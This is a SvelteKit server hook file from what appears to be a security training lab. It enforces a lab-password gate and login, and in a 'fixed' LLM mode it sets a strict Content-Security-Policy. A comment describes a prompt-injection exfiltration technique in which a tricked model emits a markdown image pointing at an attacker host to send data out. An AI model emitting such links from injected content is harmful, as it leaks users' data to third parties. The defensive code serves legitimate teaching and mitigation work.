import type { Handle } from '@sveltejs/kit/hooks';
import { userFromCookies } from '#lib/server/auth.js';
import { getMode } from '#lib/server/lab.js';
import { ensureSeeded } from '#lib/server/seed.js';
import { gatePassed } from '#lib/server/gate.js';

let seeded = false;

export const handle: Handle = async ({ event, resolve }) => {
	if (!seeded) {
		await ensureSeeded();
		seeded = true;
	}

	const path = event.url.pathname;
	if (path !== '/gate' && path !== '/api/gate' && !(await gatePassed(event.cookies))) {
		if (path.startsWith('/api/')) return new Response('Lab password required', { status: 401 });
		return new Response(null, { status: 303, headers: { location: '/gate' } });
	}

	event.locals.user = await userFromCookies(event.cookies);

	if (!event.locals.user && !['/login', '/api/login', '/gate', '/api/gate'].includes(path)) {
		if (path.startsWith('/api/')) return new Response('Not signed in', { status: 401 });
		return new Response(null, { status: 303, headers: { location: '/login' } });
	}

	const response = await resolve(event);

	// Part of the LLM fix (output handling): once fixed, the browser refuses to load images from
	// anywhere but this site, so a model tricked into emitting ![](https://attacker/...) cannot
	// send data out even if the renderer let the image through.
	if ((await getMode('llm')) === 'fixed') {
		response.headers.set(
			'Content-Security-Policy',
			"default-src 'self'; img-src 'self' data:; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; connect-src 'self'; frame-ancestors 'none'"
		);
	}
	response.headers.set('X-Content-Type-Options', 'nosniff');
	response.headers.set('Referrer-Policy', 'same-origin');
	return response;
};
